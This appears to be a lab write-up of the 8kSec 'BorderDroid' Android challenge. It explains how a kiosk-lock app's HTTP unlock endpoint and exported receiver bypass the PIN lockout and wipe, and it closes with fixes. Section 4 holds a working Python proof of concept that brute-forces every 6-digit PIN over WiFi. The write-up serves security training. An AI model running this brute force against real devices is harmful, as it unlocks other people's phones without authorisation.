---
title: "BorderDroid — 8kSec (Kiosk lock bypass via HTTP brute-force)"
published: 2026-08-04
description: "A kiosk-lock app's remote unlock path (HTTP on :8080 + exported receiver) bypasses the UI's lockout/wipe and has no rate limiting, so the 6-digit PIN is brute-forceable over WiFi."
tags: [android, 8ksec, mobile-hacking-lab, exported-components, http-server, brute-force, logic-flaw]
category: "mobile"
draft: false
---

> [!NOTE]
> **8kSec Battlegrounds: Android** · *BorderDroid — International Border Protection* · `com.eightksec.borderdroid`. A kiosk lock defeated by a remote unlock path that skips every protection the UI enforces.
> **Tools:** jadx · Python (PoC) · ADB.

## 1. Executive summary

BorderDroid locks a device behind a **6-digit PIN** and claims to wipe data after failed attempts. But it runs an **HTTP server (`HttpUnlockService`) on port 8080** that accepts remote unlock requests, and the **`RemoteTriggerReceiver` is exported with no permission**. The remote path **bypasses the lockout/wipe** (which lives only in the `PinEntryActivity` UI) and has **no rate limiting** — so an attacker on the same WiFi can brute-force all 1,000,000 PINs without triggering a wipe.

## 2. Architecture

```xml
<service  android:name="...service.HttpUnlockService"  android:exported="false"
          android:foregroundServiceType="specialUse"/>
<receiver android:name="...receiver.RemoteTriggerReceiver" android:exported="true">
  <intent-filter><action android:name="...ACTION_PERFORM_REMOTE_TRIGGER"/></intent-filter>
</receiver>
```

The HTTP endpoint forwards the PIN to the receiver, which validates it directly:

```text
POST /unlock   Content-Type: application/json
{"pin":"123456"}
```
```java
// HttpUnlockService → broadcast
Intent i = new Intent("ACTION_PERFORM_REMOTE_TRIGGER");
i.putExtra("pin", receivedPin); sendBroadcast(i);
// RemoteTriggerReceiver
boolean valid = new PinStorage().verifyPin(context, intent.getStringExtra("pin"));
```

## 3. The flaw

Two independent unlock paths with **inconsistent security**: the UI (`PinEntryActivity`) counts failures and wipes; the network path (`/unlock` → receiver → `PinStorage.verifyPin`) counts nothing. No rate limiting, no lockout, no wipe on the remote path — and the receiver is callable by any local app too.

## 4. Exploitation — brute force over WiFi

```python
import requests
for pin in range(1_000_000):
    p = f"{pin:06d}"
    r = requests.post("http://TARGET_IP:8080/unlock", json={"pin": p})
    if "unlocked" in r.text.lower() or r.status_code == 200 and r.json().get("success"):
        print("[+] PIN:", p); break
```

The full 6-digit space falls in minutes with no wipe triggered.

## 5. Fix

Enforce the **same** lockout/wipe counter in `PinStorage.verifyPin()` so every path shares it; add rate limiting / exponential back-off on the HTTP endpoint; bind the server to loopback or remove it; make `RemoteTriggerReceiver` non-exported or permission-guarded; and never trust a PIN count enforced only in the UI layer.

## Certificate

![8kSec certificate — BorderDroid, Ahmed Alnajjar](/img/certs/8ksec/cert4-1.png)
